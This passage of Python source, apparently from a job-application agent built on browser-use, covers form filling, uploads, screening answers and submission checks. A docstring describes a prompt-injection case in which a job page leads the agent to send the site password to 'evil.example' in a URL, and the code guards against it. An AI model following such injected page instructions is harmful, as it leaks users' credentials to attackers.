    """Whether (possibly nested) action params hold anything browser-use would swap for a secret."""
    if isinstance(value, str):
        # browser-use replaces <secret>key</secret> anywhere in a string, and a string that IS a key
        return "<secret>" in value or value in keys
    if isinstance(value, dict):
        return any(_carries_secret(v, keys) for v in value.values())
    if isinstance(value, (list, tuple)):
        return any(_carries_secret(v, keys) for v in value)
    return False


async def _element_document_url(browser_session, node) -> str:
    """URL of the document an element lives in: its iframe's when it's inside one, else the tab's."""
    parent = node.parent_node
    while parent is not None and parent.node_type != NodeType.DOCUMENT_NODE:
        parent = parent.parent_node
    if parent is None:
        return ""  # no owning document in the tree: treat as unknown
    frame_owner = parent.parent_node  # the <iframe> element whose document this is; None for the tab's
    if frame_owner is None:
        return browser_session.session_manager.get_target(node.target_id).url
    # In-process iframes (all of them in Docker, where browser-use turns site isolation off) share the
    # tab's target, so ask the frame tree — what browser-use itself uses to find an iframe's target.
    frames, _ = await browser_session.get_all_frames()
    return (frames.get(frame_owner.frame_id) or {}).get("url", "")


async def _input_target_in_scope(browser_session, index, sensitive_data: dict) -> bool:
    """
    browser-use checks the TAB's URL against the secret's scope, but the field being typed into can
    sit in a cross-origin iframe the job page embeds: check the URL of the field's own document.
    """
    patterns = [pattern for pattern, value in sensitive_data.items() if isinstance(value, dict)]
    try:
        node = await browser_session.get_element_by_index(index)
        if node is None:
            return True  # stale index: browser-use types nothing and tells the agent so
        url = await _element_document_url(browser_session, node)
    except Exception:
        return False
    return any(match_url_with_domain_pattern(url or "", pattern) for pattern in patterns)


# What the agent that clicks submit has no business doing: the form has been checked as it stands.
_NOT_WHEN_SENDING = ["input", "upload_file", "select_dropdown", "send_keys", "navigate", "search", "evaluate", "write_file",
                     "replace_file", "switch", "close"]


# After an upload: a box whose page says the upload failed, or that holds a file it doesn't take (a CV put in
# Workable's "Photo" box, which comes first and takes only images).
_UPLOAD_TROUBLE_JS = r"""(ext) => {
  const out = [];
  const name = i => ((i.getAttribute('aria-labelledby') || '').split(/\s+/).filter(Boolean).slice(0, 1)   // its label, not its button
    .map(id => { const n = document.getElementById(id); return n ? n.textContent : ''; }).join(' ')
    || (i.labels && i.labels[0] ? i.labels[0].textContent : '') || 'an upload box').replace(/\s+/g, ' ').trim().slice(0, 60);
  for (const i of document.querySelectorAll('input[type=file]')) {
    let box = i;
    for (let k = 0; k < 3 && box.parentElement; k++) box = box.parentElement;
    const said = (box.innerText || '').replace(/\s+/g, ' ')
      .match(/something went wrong[^.]*\.?|upload(?:ing)? failed[^.]*\.?|could ?n[o']t (?:be )?upload(?:ed)?[^.]*\.?/i);
    if (said) out.push('“' + name(i) + '” says: ' + said[0].slice(0, 120));
    const accept = (i.accept || '').toLowerCase().split(',').map(a => a.trim()).filter(Boolean);
    if (i.files && i.files.length && accept.length && ext && !accept.includes(ext)
        && !accept.some(a => a.endsWith('/*')))
      out.push('the file went into “' + name(i) + '”, which takes only ' + accept.filter(a => a.startsWith('.')).join(' '));
  }
  return JSON.stringify(out);
}"""


async def _upload_trouble(browser_session, path: str) -> list[str]:
    """What the page shows went wrong with the upload just made: [] when nothing did, or it can't be read."""
    ext = os.path.splitext(path or "")[1].lower()
    try:
        send, session_id = await form_widgets._tab(browser_session)
        result = await send.Runtime.evaluate(
            params={"expression": f"({_UPLOAD_TROUBLE_JS})({json.dumps(ext)})", "returnByValue": True}, session_id=session_id)
        return [str(t) for t in json.loads(result["result"]["value"])]
    except Exception:
        return []


async def _checked_upload(action, browser_session, result: ActionResult) -> ActionResult:
    """An upload's result, with what the page shows went wrong with it: the agent took a failed upload as done."""
    calls = action.model_dump(exclude_unset=True)
    upload = calls.get("upload_file")
    if not upload or result.error:
        return result
    await asyncio.sleep(2.5)        # the page sends the file off before it shows it, or says it failed
    trouble = await _upload_trouble(browser_session, str(upload.get("path") or ""))
    if not trouble:
        return result
    # What went wrong, never the file's name: the run logs don't keep tool results otherwise.
    logger.info("upload_file: the page shows the upload didn't take (%d problem(s))", len(trouble))
    return ActionResult(error="The upload didn't take: " + "; ".join(trouble) + ". Upload the file again with the "
                              "index of the right box's own upload button (the CV/resume box for a CV).")


async def _escape_on_workable(action, browser_session) -> str | None:
    """Why an Escape key the agent sends is refused: on Workable it closes the whole application, filled or not.
    None for any other action, key or site."""
    from urllib.parse import urlparse
    try:
        calls = action.model_dump(exclude_unset=True)
        keys = str((calls.get("send_keys") or {}).get("keys") or "")
        if not re.search(r"\besc(?:ape)?\b", keys, re.I):
            return None
        host = urlparse(await browser_session.get_current_page_url() or "").hostname or ""
    except Exception:
        return None
    if host != "workable.com" and not host.endswith(".workable.com"):
        return None
    logger.info("refused Escape on a Workable page")
    return ("Refused 'send_keys': on Workable, Escape closes the whole application form. To close an open "
            "dropdown or list, click an empty part of the page instead. Nothing was done.")


def _secret_scoped_tools(exclude: list[str] = ()) -> "Tools":
    """
    Tools for an Agent that holds the job-site password: the password can only be TYPED, into a field
    of the site it's scoped to. browser-use 0.11.13 swaps the placeholder into the params of ANY action
    while the tab is in scope, so a prompt-injected job page could get the agent to navigate to
    https://evil.example/?p=<secret>job_password</secret> (or evaluate / done it). Here every action but
    `input` runs without the secrets, and one that carries a placeholder is refused instead.
    """
    tools = Tools(exclude_actions=["screenshot", *exclude])  # what Agent builds itself when use_vision=False
    act = tools.act

    async def guarded_act(action, browser_session, sensitive_data=None, **kwargs):
        refused = await _escape_on_workable(action, browser_session)
        if refused:
            return ActionResult(error=refused)
        if sensitive_data:
            # The same view of the action that Tools.act executes (an ActionModel or its RootModel union).
            calls = {name: params for name, params in action.model_dump(exclude_unset=True).items()
                     if params is not None}
            typing = list(calls) == ["input"]
            keys = _secret_keys(sensitive_data)
            carrying = ", ".join(name for name, params in calls.items() if _carries_secret(params, keys))
            if carrying and not typing:
                error = (f"Refused '{carrying}': a <secret> placeholder can only be typed into a form field "
                         f"with 'input'. Nothing was done.")
            elif carrying and not await _input_target_in_scope(browser_session, calls["input"].get("index"),
                                                               sensitive_data):
                error = ("Refused 'input': that field isn't on the site the password belongs to, so the "
                         "password was not typed. Nothing was done.")
            else:
                error = None
            if error:
                logger.warning("refused browser action %s: it carries the password placeholder", carrying)
                return ActionResult(error=error)
            if not typing:
                sensitive_data = None
        result = await act(action, browser_session, sensitive_data=sensitive_data, **kwargs)
        return await _checked_upload(action, browser_session, result)

    tools.act = guarded_act
    return tools


# Answers the candidate gave in the review, put on the paused form by a short follow-up agent.
_MAX_REVIEW_ANSWERS = 20
_FILL_TASK = (
    "The job application form on the current page has been filled in, and the candidate has now answered some "
    "questions that were left blank (or rewritten an answer). Put each answer below on the form exactly as given: "
    "choose the given option for a dropdown, radio or checkbox question, type the given text into a text box, and "
    "use fill_answer for a written answer. Change nothing else, don't navigate away, and do NOT submit the form "
    "or click any button that sends it. Then call done with success=true, or with success=false naming each "
    "question you couldn't find on the page.\n\n"
)


def _review_answers(raw) -> list[dict]:
    """The answers a review 'answers' command carries, checked: [{question, answer, kind, options}]."""
    out = []
    for item in raw if isinstance(raw, list) else []:
        if not isinstance(item, dict):
            continue
        question = " ".join(str(item.get("question") or "").split())[:500]
        answer = str(item.get("answer") or "").strip()[:5000]
        if not question or not answer:
            continue
        # As many as answers._MAX_OPTIONS (not imported: answers imports agent, which imports this module).
        options = [str(o)[:200] for o in item.get("options") or [] if isinstance(o, str)][:1000]
        kind = "written" if item.get("kind") == "written" else "fact"
        out.append({"question": question, "answer": answer, "kind": kind, "options": options})
    return out[:_MAX_REVIEW_ANSWERS]


async def _fill_with_agent(llm, browser_session, sensitive_data: dict | None, answers: list[dict],
                           secret: str = "") -> tuple[bool, str]:
    """Run a short follow-up agent on the paused form that puts the review's answers in. Like the submit
    agent it gets the password-scoped tools, plus fill_answer for the written answers."""
    numbered = {n: {**a, "source": "saved"} for n, a in enumerate(answers, 1)}
    task = _FILL_TASK + "Answers:\n" + "\n".join(_answer_line(n, a) for n, a in numbered.items())
    tools = _secret_scoped_tools()
    _add_fill_answer(tools, browser_session, numbered)
    try:
        agent = Agent(task=task, llm=llm, browser_session=browser_session, use_vision=False, use_judge=False,
                      directly_open_url=False, tools=tools, sensitive_data=sensitive_data)
        history = await agent.run(max_steps=min(4 + 2 * len(answers), 16))
        return bool(history.is_successful()), _redact(history.final_result() or "", secret)[:300]
    except Exception as exc:
        error = _redact(str(exc), secret)
        logger.warning("review fill agent failed: %s", error)
        return False, error[:300]


# What the page says once the button's been clicked: lines that confirm an application went in, and whether the form's
# own submit button is still there.
_AFTER_SUBMIT_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  const confirms = new RegExp([
    "thank(s| you)( so much| very much)? for (applying|submitting|your application|completing)",
    "(your )?application (has been |was |is )?(successfully |now )?(submitted|received|sent|complete)\\b",
    "(we|we've|we have)( have)? (successfully )?received your application",
    "successfully (applied|submitted)", "you('ve| have) (successfully )?applied"].join("|"), "i");
  // A form says these before anything is sent: "your application will be …", "once your application is submitted".
  const notYet = /\b(once|after|when|before|if|until|unless|will be|not|cannot|can't|couldn't|failed|error)\b/i;
  const sends = /\bsubmit\b|\bsend\b.*\bapplication\b/i;
  const lines = [];
  let button = false;
  for (const doc of docs) {
    const text = (doc.body && doc.body.innerText) || '';
    for (const line of text.split(/\n+/).map(l => l.trim()).filter(Boolean))
      if (line.length < 400 && confirms.test(line.replace(/\u2019/g, "'")) && !notYet.test(line)) lines.push(line.slice(0, 200));
    for (const el of doc.querySelectorAll('button, input[type=submit], [role=button]')) {
      const words = (el.value || el.textContent || el.getAttribute('aria-label') || '').trim();
      const style = doc.defaultView.getComputedStyle(el);
      const box = el.getBoundingClientRect();
      if (sends.test(words) && style.display !== 'none' && style.visibility !== 'hidden'
          && (box.width > 0 || box.height > 0)) button = true;
    }
  }
  return JSON.stringify({lines: lines.slice(0, 10), button});
}"""


async def _page_after_submit(browser_session) -> dict | None:
    """{lines, button} (see _AFTER_SUBMIT_JS); None when the page can't be read."""
    try:
        page, _ = await _focused_page(browser_session)
        seen = json.loads(await page.evaluate(_AFTER_SUBMIT_JS))
        return seen if isinstance(seen, dict) and isinstance(seen.get("lines"), list) else None
    except Exception as exc:
        logger.debug("reading the page after submit failed: %s", exc)
        return None


def _confirmation(before: dict | None, after: dict | None) -> str:
    """A line on the page saying the application went in ("Thank you for applying") that wasn't there `before`."""
    new = [line for line in (after or {}).get("lines", []) if line not in (before or {}).get("lines", [])]
    return new[0] if new else ""


def _went_in(ok: bool, detail: str, before: dict | None, after: dict | None) -> tuple[bool, str]:
    """The submit agent's verdict, set against the page itself: a confirmation that wasn't there before counts even when
    the agent ran out of steps before seeing it, and its "done" doesn't while the form's submit button is still there
    and nothing confirms it."""
    if after is None:
        return ok, detail
    new = _confirmation(before, after)
    if new:
        return True, detail if ok and detail else new
    if ok and after.get("button"):
        return False, f"The form is still on the page with nothing to say it was sent. {detail}".strip()
    return ok, detail


async def _submit_with_agent(llm, browser_session, sensitive_data: dict | None,
                             secret: str = "") -> tuple[bool, str]:
    """Run a tiny follow-up agent on the same (kept-alive) browser to click the final submit, and check on the page that
    it went in. `secret` (the job-site password) is masked out of the detail it returns for the client."""
    before = await _page_after_submit(browser_session)
    try:
        agent = Agent(
            task=_SUBMIT_TASK, llm=llm, browser_session=browser_session,
            use_vision=False, use_judge=False, directly_open_url=False,
            # The page can mirror the typed password into the DOM (React controlled inputs keep the
            # value attribute in sync): with sensitive_data browser-use masks it in this agent's prompts.
            tools=_secret_scoped_tools(_NOT_WHEN_SENDING), sensitive_data=sensitive_data,
        )
        history = await agent.run(max_steps=_MAX_SUBMIT_STEPS)
        ok, detail = bool(history.is_successful()), _redact(history.final_result() or "", secret)[:200]
    except Exception as exc:
        detail = _redact(str(exc), secret)[:200]
        logger.warning("submit agent failed: %s", detail)
        ok = False
    if not ok and await _code_asked(browser_session):
        return False, detail        # "Thank you for applying: enter the code we sent you" isn't sent yet
    ok, detail = _went_in(ok, detail, before, await _page_after_submit(browser_session))
    return ok, _redact(detail, secret)[:200]


# ── Documents, the cover-letter box and the empty-field check ───────────────

def upload_name(persona: dict, kind: str) -> str:
    """'Ada_Lovelace_CV.pdf': the name an employer sees on an uploaded document (stored files are
    named by id). ASCII only, since some applicant-tracking systems mangle anything else."""
    core = persona.get("core_info") or {}
    words: list[str] = []
    for part in (core.get("first_name"), core.get("last_name"), kind):
        plain = unicodedata.normalize("NFKD", str(part or "")).encode("ascii", "ignore").decode()
        words += re.findall(r"[A-Za-z0-9]+", plain)
    return "_".join(words) + ".pdf"


def _named_copy(src: str, folder: str, name: str) -> str:
    if not src or not os.path.isfile(src):
        return ""
    dest = os.path.join(folder, name)
    shutil.copyfile(src, dest)
    return dest


# Focus the element, scroll it into view and select what it holds, so an insert replaces it.
_SELECT_CONTENTS_JS = """function () {
  this.scrollIntoView({block: 'center'});
  this.focus();
  if (typeof this.select === 'function') { this.select(); return; }
  const range = document.createRange();
  range.selectNodeContents(this);
  const selection = window.getSelection();
  selection.removeAllRanges();
  selection.addRange(range);
}"""


async def _paste_text(browser_session, node, text: str) -> str:
    """
    Replace a text box's contents with `text` in one go and return what the box then holds. One CDP
    insertText fires the input events a paste would, so React-controlled boxes take it. browser-use's
    `input` types key by key and needs the model to write the whole letter into the action, which it
    chunks, trims or retypes: a 500-word letter took a live run 20+ steps.
    """
    cdp = await browser_session.cdp_client_for_node(node)
    send, session_id = cdp.cdp_client.send, cdp.session_id
    resolved = await send.DOM.resolveNode(params={"backendNodeId": node.backend_node_id}, session_id=session_id)
    object_id = resolved["object"]["objectId"]
    await send.Runtime.callFunctionOn(
        params={"objectId": object_id, "functionDeclaration": _SELECT_CONTENTS_JS}, session_id=session_id)
    await send.Input.insertText(params={"text": text}, session_id=session_id)
    held = await send.Runtime.callFunctionOn(
        params={"objectId": object_id, "returnByValue": True,
                "functionDeclaration": "function () { return 'value' in this ? this.value : this.innerText; }"},
        session_id=session_id)
    return str((held.get("result") or {}).get("value") or "")


# ── The form's questions ────────────────────────────────────────────────────
# Every screening question goes through answer_questions, which asks the run's answerer (answers.py in
# production: the answer bank, then the persona, then a draft for written ones) and records each answer
# with its source for the review. The fill agent is never given the facts to answer from itself.

Answerer = Callable[[list[dict]], Awaitable[list[dict]]]


class FormQuestion(BaseModel):
    question: str = Field(description="The question's label exactly as the form shows it")
    index: int | None = Field(default=None, description="The index of the question's field: its text box, dropdown "
                                                       "or first checkbox/radio button")
    options: list[str] = Field(default_factory=list,
                               description="Its choices, for a dropdown, radio or checkbox question")
    max_length: int | None = Field(
        default=None, description="The text box's own character limit (its maxlength attribute), if it has one. "
                                  "Leave it out for a word limit the question states: that stays in the question.")


class AnswerQuestionsParams(BaseModel):
    questions: list[FormQuestion]


class FieldValue(BaseModel):
    index: int = Field(description="The field's index")
    label: str = Field(description="The field's label as the form shows it")
    value: str = Field(description="What to put in it: the text, or the dropdown option / checkbox label to choose")


class FillFieldsParams(BaseModel):
    fields: list[FieldValue]


class FillAnswerParams(BaseModel):
    index: int = Field(description="The index of the text box (a textarea, input or rich-text editor)")
    answer: int = Field(description="The answer's number, as answer_questions numbered it")


async def _no_answers(questions: list[dict]) -> list[dict]:
    """The answerer when a run has none: nothing is known, so nothing is stated."""
    return [{"question": q["question"], "options": q.get("options") or [], "kind": "fact", "source": "needs_you",
             "answer": "", "because": "", "bank_id": "", "flags": []} for q in questions]


def _question_key(question: str) -> str:
    return " ".join(re.findall(r"[a-z0-9]+", str(question or "").lower()))


def _answer_line(n: int, result: dict) -> str:
    question = result["question"]
    if result["source"] == "needs_you" or not result["answer"]:
        return (f'{n}. "{question}": LEAVE BLANK. Only the candidate can answer this; don\'t pick or type '
                f"anything for it.")
    if result["kind"] == "written":
        return (f'{n}. "{question}": a written answer ({len(result["answer"])} characters). Put it in with '
                f"fill_answer(index=<the text box's index>, answer={n}); never type it yourself.")
    if result.get("multi") and "; " in result["answer"]:
        return f'{n}. "{result["question"]}": choose each of: {result["answer"]}'
    verb = "choose" if result.get("options") else "enter"
    return f'{n}. "{question}": {verb} "{result["answer"]}"'


def _takes(info: dict) -> dict:
    """What the field says about an answer to it: whether it takes several of its options, and whether it must have one."""
    out = {"multi": bool(info.get("multi") or info.get("kind") == form_widgets.CHECKBOX and len(info.get("options") or []) > 1)}
    if isinstance(info.get("required"), bool):
        out["required"] = info["required"]
    return out


def _is_helper_text(label: str, info: dict) -> bool:
    """Whether `label` is the text the form shows with the field rather than its label: DV Trading's agent gave
    "Undergrad Discipline(s)" as "If you have multiple disciplines, please select all that apply." A few words at
    least, so a short label doesn't match any field that happens to mention it."""
    key = _question_key(label)
    return len(key.split()) >= 4 and key in _question_key(info.get("details") or "")


async def _field_at(browser_session, index: int | None, label: str):
    """((field, description), "") for the field labelled `label`: the element at `index` when that is it, else
    the one field on the page with that label. (None, why) when there's neither."""
    why = "no index given"
    if index is not None:
        node = await browser_session.get_element_by_index(index)
        if node is None:
            why = f"element {index} isn't available (the page may have changed)"
        else:
            try:
                field = await form_widgets.Field(browser_session, node).open()
                info = await field.describe()
                shown = info.get("group") or info.get("label") or ""
                if form_widgets.same_question(shown, label) or _is_helper_text(label, info):
                    return (field, info), ""
                why = f"element {index} is labelled “{shown[:80]}”, not “{label[:80]}”"
            except Exception as exc:
                why = f"couldn't read element {index}: {type(exc).__name__}"
    # The agent's index is often from an earlier view of the page, or made up: find the field by its label.
    try:
        field = await form_widgets.find_by_label(browser_session, label)
        if field:
            info = await field.describe()
            if form_widgets.same_question(info.get("group") or info.get("label") or "", label):
                return (field, info), ""
    except Exception as exc:
        logger.debug("finding %r by its label failed: %s", label[:60], exc)
    return None, why


def _add_fill_fields(tools, browser_session, asked: dict[str, dict], filled: set[str],
                     tried: dict[str, str] | None = None) -> None:
    """Register fill_fields, which fills several fields at once and checks each took (form_widgets.fill). The value
    it was given for each field goes into `tried`, by the field's label."""
    tried = tried if tried is not None else {}
    @tools.action(
        "Fill several of the form's fields in one step and check each one took: text boxes, dropdowns (searchable "
        "ones too: it opens them, searches and picks the option), checkboxes and radio buttons. Give each field's "
        "index, its label as shown, and the value. Use it for the applicant's details (name, email, phone, country, "
        "city, school, degree, links); answer_questions fills anything asked as a question.",
        param_model=FillFieldsParams)
    async def fill_fields(params: FillFieldsParams) -> ActionResult:
        blank = [q["question"] for q in asked.values() if q.get("source") == "needs_you"]
        answered = [q["question"] for q in asked.values() if q.get("source") != "needs_you" and q.get("answer")]
        lines = []
        for item in params.fields[:25]:
            if any(form_widgets.same_question(item.label, q) for q in blank):
                lines.append(f"- “{item.label}”: NOT filled. Only the candidate can answer it: leave it blank.")
                continue
            found, why = await _field_at(browser_session, item.index, item.label)
            if not found:
                # Cambridge Consultants' two "Country" fields, asked for with stale indexes: the label alone can't say
                # which, so the first of them still empty takes it (the agent then typed both in itself).
                found = await _first_empty_labelled(browser_session, item.label)
            if not found:
                lines.append(f"- “{item.label}”: NOT filled: {why}. Check the index.")
                continue
            shown = found[1].get("group") or found[1].get("label") or ""
            # A question, consent or declaration is answer_questions' (Catapult's demographic-data consent was ticked
            # here, never asked). The field's own label is checked too: the agent can give it a short one.
            if any(_asks_something(label) and not any(form_widgets.same_question(label, a) for a in answered)
                   for label in (item.label, shown)):
                lines.append(f"- “{item.label}”: NOT filled. It asks or states something (a question, consent or "
                             f"declaration): get its answer with answer_questions, never fill it yourself.")
                continue
            ok, detail = await form_widgets.fill_field(found[0], item.value)
            tried[shown or item.label] = item.value
            # The label and whether it took, never the value: the run logs don't keep tool results otherwise.
            logger.info("fill_fields: %r %s", (shown or item.label)[:80], "filled" if ok else "not filled")
            if ok:
                filled.update({item.label, shown})
            line = (f"- “{item.label}”: filled with “{detail}”. Done; leave it." if ok
                    else f"- “{item.label}”: NOT filled: {detail}.")
            # Two fields can share a label: filling the phone's dial-code "Country" left the address's "Country"
            # empty, and the agent took it as done.
            same = await form_widgets.label_count(browser_session, shown or item.label)
            if ok and same > 1:
                line += (f" The page has {same} fields labelled “{item.label}”: this was element {item.index}. Fill "
                         f"the other one too if it's empty.")
            lines.append(line)
        text = "Fields:\n" + "\n".join(lines)
        # What's still to do, as the final check will see it; questions left for the candidate aren't listed.
        empty = [label for label in await _empty_required_fields(browser_session)
                 if not any(form_widgets.same_question(label, q) for q in blank)]
        if empty:
            text += "\nRequired fields still empty on the page: " + "; ".join(f"“{label}”" for label in empty)
        return ActionResult(extracted_content=text, long_term_memory=text)


async def _first_empty_labelled(browser_session, label: str):
    """(field, description) for the first of the fields sharing `label` that's still empty; None when fewer than two
    fields share it, or none of them is empty."""
    try:
        fields = await form_widgets.labelled_fields(browser_session, label)
        if len(fields) < 2:
            return None
        for field in fields:
            field = await field.open()
            if not any(h.strip() for h in await field.held()):
                return field, await field.describe()
    except Exception as exc:
        logger.debug("finding an empty field labelled %r failed: %s", label[:60], exc)
    return None


async def _label_of(browser_session, node) -> str:
    try:
        info = await (await form_widgets.Field(browser_session, node).open()).describe()
        return info.get("group") or info.get("label") or ""
    except Exception:
        return ""


def _add_fill_answer(tools, browser_session, numbered: dict[int, dict], filled: set[str] | None = None) -> None:
    """Register fill_answer, which pastes answer `numbered[n]` whole into a text box."""
    @tools.action(
        "Put a written answer into its text box in one step: give the box's index and the answer's number. It "
        "replaces whatever the box holds.",
        param_model=FillAnswerParams)
    async def fill_answer(params: FillAnswerParams) -> ActionResult:
        result = numbered.get(params.answer)
        if not result or not result.get("answer"):
            return ActionResult(error=f"There's no answer numbered {params.answer} to fill in.")
        node = await browser_session.get_element_by_index(params.index)
        if node is None:
            return ActionResult(error=f"Element index {params.index} isn't available - the page may have changed.")
        text = result["answer"]
        try:
            limit = (await (await form_widgets.Field(browser_session, node).open()).describe()).get("maxLength")
        except Exception:
            limit = None
        if limit and len(text) > limit:
            return ActionResult(error=f"Element {params.index} takes at most {limit} characters and answer {params.answer} "
                                      f"has {len(text)}. Nothing was filled: call answer_questions again for "
                                      f"“{result['question']}” with max_length={limit}.")
        try:
            held = await _paste_text(browser_session, node, text)
        except Exception as exc:
            return ActionResult(error=f"Couldn't fill element {params.index}: {type(exc).__name__}: {exc}"[:300])
        if " ".join(held.split()) != " ".join(text.split()):
            return ActionResult(error=f"Filled, but element {params.index} now holds {len(held)} characters, not "
                                      f"the answer's {len(text)}: check it is the box for that question.")
        if filled is not None:
            filled.update({result["question"], await _label_of(browser_session, node)})
        done = f"Filled answer {params.answer} ({len(text)} characters) into element {params.index}."
        return ActionResult(extracted_content=done, long_term_memory=done)


def _apply_tools(cover_letter: str, browser_session, answerer: Answerer | None = None,
                 asked: dict[str, dict] | None = None, filled: set[str] | None = None,
                 tried: dict[str, str] | None = None, turns: "_Turns | None" = None) -> "Tools":
    """The fill agent's tools: the password-scoped set, answer_questions and fill_answer (recording what
    was answered in `asked`, by question), fill_fields, and paste_cover_letter when there's a letter. The
    labels of the fields these tools filled go into `filled`; anything else on the form the agent did itself."""
    tools = _secret_scoped_tools()
    answerer = answerer or _no_answers
    asked = asked if asked is not None else {}
    filled = filled if filled is not None else set()
    tried = tried if tried is not None else {}
    numbered: dict[int, dict] = {}

    @tools.action(
        "Get the candidate's answers to the form's questions: every field whose label is a question (education ones "
        "too), but not plainly labelled name, contact, education or employment fields, or file uploads. Call it "
        "once per page with all of the page's "
        "questions, before filling them in, and give each one's label exactly as shown, with its options for a "
        "dropdown, radio or checkbox question. Then fill in exactly what it returns.",
        param_model=AnswerQuestionsParams)
    async def answer_questions(params: AnswerQuestionsParams) -> ActionResult:
        questions, fields = [], {}
        for q in params.questions:
            if not q.question.strip():
                continue
            question = q.model_dump(exclude={"index"})
            # With the field's index, its real options are read off the page (a searchable dropdown shows none
            # until it's opened), so the answer is one of them; the answer is then put on the form here.
            found = (await _field_at(browser_session, q.index, q.question))[0]
            if found:
                # Asked as the form labels it when the agent gave the text under the label instead ("If you have
                # multiple disciplines…" reads as a case the facts don't show); that text goes with it as details.
                shown = (found[1].get("group") or found[1].get("label") or "").replace("*", "").strip()
                if shown and _is_helper_text(q.question, found[1]):
                    question["question"] = shown
                fields[_question_key(question["question"])] = found
                if not question.get("max_length") and found[1].get("maxLength"):
                    question["max_length"] = found[1]["maxLength"]
                if found[1].get("details"):
                    question["details"] = found[1]["details"]
                question.update(_takes(found[1]))
                # Read even when the agent gave options: it lists only what's on screen (DV Trading's 83 disciplines
                # came as the last 17, without Computer Science). A type-ahead lists fewer until typed into: the
                # agent's then stand.
                if found[1]["kind"] != form_widgets.TEXT:
                    try:
                        on_page = await form_widgets.read_options(found[0])
                        if len(on_page) >= len(question["options"]):
                            question["options"] = on_page
                    except Exception as exc:
                        logger.debug("reading options failed: %s", exc)
            questions.append(question)
        if not questions:
            return ActionResult(error="Give at least one question.")
        try:
            results = await answerer(questions)
        except Exception as exc:
            logger.warning("answering the form's questions failed: %s", exc)
            results = await _no_answers(questions)
        lines = []
        for result in results:
            n = len(numbered) + 1
            numbered[n] = result
            asked[_question_key(result["question"])] = result
            line = _answer_line(n, result)
            found = fields.get(_question_key(result["question"]))
            if found and result["source"] != "needs_you" and result["answer"] and not result["options"] \
                    and found[1]["kind"] != form_widgets.TEXT:
                # Answered without the dropdown's options (they didn't show when read): read them now and ask again,
                # so the answer is one of them, or left for the candidate, never free text the form won't take.
                try:
                    options = await form_widgets.read_options(found[0])
                    if options:
                        again = await answerer([{"question": result["question"], "options": options, "max_length": None,
                                                 "details": found[1].get("details", ""), **_takes(found[1])}])
                        if again:
                            result = numbered[n] = asked[_question_key(result["question"])] = again[0]
                            line = _answer_line(n, result)
                except Exception as exc:
                    logger.debug("asking again with the options failed: %s", exc)
            if found and result["source"] != "needs_you" and result["answer"]:
                ok, detail = await form_widgets.fill_field(found[0], result["answer"])
                if ok:
                    filled.update({result["question"], found[1].get("group") or found[1].get("label") or ""})
                line = (f'{n}. "{result["question"]}": filled in with "{detail[:120]}". Done; leave it.' if ok
                        else f"{line} (It couldn't be filled in automatically: {detail}.)")
            lines.append(line)
        text = "Answers:\n" + "\n".join(lines)
        return ActionResult(extracted_content=text, long_term_memory=text)

    _add_fill_answer(tools, browser_session, numbered, filled)
    _add_fill_fields(tools, browser_session, asked, filled, tried)
    if not cover_letter.strip():
        return tools

    @tools.action(
        "Fill a cover-letter text box with the candidate's whole cover letter in one step: give the index of "
        "the box (a textarea or rich-text editor). It replaces whatever the box holds. Use this instead of "
        "typing the letter.")
    async def paste_cover_letter(index: int) -> ActionResult:
        node = await browser_session.get_element_by_index(index)
        if node is None:
            return ActionResult(error=f"Element index {index} isn't available - the page may have changed.")
        try:
            held = await _paste_text(browser_session, node, cover_letter)
        except Exception as exc:
            return ActionResult(error=f"Couldn't paste into element {index}: {type(exc).__name__}: {exc}"[:300])
        if " ".join(held.split()) != " ".join(cover_letter.split()):
            return ActionResult(error=f"Pasted, but element {index} now holds {len(held)} characters, not the "
                                      f"letter's {len(cover_letter)}: check it is the cover-letter box.")
        filled.add(await _label_of(browser_session, node))
        done = f"Pasted the whole cover letter ({len(cover_letter)} characters) into element {index}."
        return ActionResult(extracted_content=done, long_term_memory=done)

    if turns is not None:
        @tools.action(
            "Hand the page to the candidate and wait for them. Call it, instead of trying yourself, when the page "
            "shows a check that you're a person (a CAPTCHA, an 'I'm not a robot' box, a picture puzzle), asks for a "
            "code sent to the candidate's email or phone, asks them to sign in and you have no password for it or it "
            "was refused, or wants a sign-in with Google, LinkedIn or another account. When it returns, the "
            "candidate is done: look at the page again and carry on with the form.",
            param_model=HandOverParams)
        async def hand_over_to_user(params: HandOverParams) -> ActionResult:
            turns.want(params.kind, params.what)
            note = f"Handed the page to the candidate: {params.what}"
            return ActionResult(extracted_content=note, long_term_memory=note)

    return tools


# Labels of required form fields still empty, read from the page: the agent's own "Needs your input"
# list is written from memory and missed a required dropdown in a live run. Covers native inputs,
# selects, radio/checkbox groups, rich-text boxes and react-select style comboboxes, whose <input>
# stays empty once an option is picked (the pick shows as a "single-value" element or in a hidden
# input beside it). A field is required when marked so or when its label ends in "*". Checked
# against a live Greenhouse form, whose dropdowns are react-select.
_EMPTY_REQUIRED_JS = r"""() => {
  const docs = [document];
  for (const frame of document.querySelectorAll('iframe')) {
    try { if (frame.contentDocument) docs.push(frame.contentDocument); } catch (e) {}
  }
  const text = node => (node && node.textContent) || '';
  const clean = t => t.replace(/[*✱]/g, ' ').replace(/\s+/g, ' ').trim();
  const starred = t => /[*✱]\s*$/.test(t.trim());
""" + form_widgets.QUESTION_HEAD_JS + r"""
  const shown = el => {
    const style = el.ownerDocument.defaultView.getComputedStyle(el);
    const box = el.getBoundingClientRect();
    return style.display !== 'none' && style.visibility !== 'hidden' && (box.width > 0 || box.height > 0);
  };
  const markedRequired = el => el.required || el.getAttribute('aria-required') === 'true' || classRequired(el.labels && el.labels[0]);
  const labelOf = (el, doc) => {
    if (el.labels && el.labels.length) return text(el.labels[0]);
    const ids = (el.getAttribute('aria-labelledby') || '').split(/\s+/).filter(Boolean);
    if (ids.length) return ids.map(id => text(doc.getElementById(id))).join(' ');
    if (el.getAttribute('aria-label')) return el.getAttribute('aria-label');
    const set = el.closest('fieldset');
    if (set && set.querySelector('legend')) return text(set.querySelector('legend'));
    return headFor(el, [el]) || el.getAttribute('placeholder') || el.getAttribute('name') || '';
  };
  const controls = 'input:not([type=hidden]), select, textarea, [contenteditable=true]';
  // The widest ancestor holding no other form control: the field's own widget.
  const ownBox = el => {
    let box = el;
    while (box.parentElement && box.parentElement.querySelectorAll(controls).length === 1) box = box.parentElement;
    return box;
  };
  const pickedInBox = el => {
    const box = ownBox(el);
    if (box.querySelector('[class*=single-value], [class*=singleValue], [class*=multi-value], [class*=multiValue]')) return true;
